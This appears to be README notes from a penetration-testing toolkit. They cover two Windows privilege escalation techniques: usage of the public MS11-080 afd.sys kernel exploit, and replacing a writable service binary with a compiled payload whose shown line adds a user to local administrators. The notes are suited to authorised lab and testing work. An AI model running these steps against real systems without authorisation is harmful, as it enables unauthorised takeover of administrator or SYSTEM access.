# Windows Kernel / Service Privilege Escalation

Two techniques: kernel exploit (MS11-080) and service binary replacement.

---

## CVE-2011-2005 — MS11-080 Afd.sys Privilege Escalation

**File:** `18176.py`
**Type:** Windows Kernel Local PrivEsc → SYSTEM
**Platform:** Windows XP SP3, Windows Server 2003 SP2 (32-bit)
**EDB:** [18176](https://www.exploit-db.com/exploits/18176)
**Author:** <ryujin@offsec.com> (Matteo Memelli)

### Vulnerability

A flaw in `afd.sys` (Ancillary Function Driver) allows local users to elevate privileges to SYSTEM via a specially crafted `DeviceIoControl` call.

### Usage

```bash
# Run on target Windows machine (Python 2)
python 18176.py -O xpsp3   # Windows XP SP3
python 18176.py -O 2k3sp2  # Windows Server 2003 SP2
```

### Check if Vulnerable

```
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
# Vulnerable: Windows XP SP3 or Server 2003 SP2 (32-bit only)
```

---

## Service Binary Replacement (useradd.c)

**File:** `useradd.c`
**Type:** Weak service permission abuse → local admin
**Platform:** Windows (any version)

### Technique

When a privileged Windows service binary is writable by a low-privileged user (`icacls` shows `Everyone:(F)`), replace it with a compiled payload that adds the current user to the local administrators group.

### Usage

```bash
# 1. Find writable privileged service binary on target
icacls "C:\Path\To\Service.exe"
# Look for: Everyone:(F) or BUILTIN\Users:(F)

# 2. Cross-compile payload on Kali
i686-w64-mingw32-gcc -o ServiceName.exe useradd.c

# 3. Transfer to target and replace the service binary
# 4. Restart the service (or reboot)
net start <ServiceName>

# 5. Verify
net localgroup administrators
```

### Customise

Edit `useradd.c` line 16 to change the target username:

```c
i=system ("net localgroup administrators <username> /add");
```
